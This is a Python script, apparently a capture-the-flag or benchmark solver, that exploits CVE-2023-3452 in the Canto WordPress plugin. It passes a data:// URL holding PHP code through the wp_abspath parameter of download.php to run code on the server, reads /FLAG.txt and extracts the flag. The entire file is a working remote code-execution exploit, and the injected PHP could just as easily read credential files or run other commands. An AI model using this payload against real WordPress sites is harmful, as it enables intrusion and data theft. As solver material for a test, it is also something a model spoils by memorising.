import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
# CVE-2023-3452, Canto <= 3.0.4: wp_abspath is passed to require_once and allow_url_include is on,
# so a data: URL is included as PHP (the appended "/wp-admin/admin.php" becomes plain output)
code = "data://text/plain,<?php echo file_get_contents('/FLAG.txt'); ?>"
url = base + '/wp-content/plugins/canto/includes/lib/download.php?wp_abspath=' + urllib.parse.quote(code)
try:
    out = urllib.request.urlopen(url).read().decode(errors='replace')
except urllib.error.HTTPError as e:
    out = e.read().decode(errors='replace')
m = re.search(r'FLAG\{[^}]+\}', out)
print(m.group(0) if m else out[:500]); sys.exit(0 if m else 1)
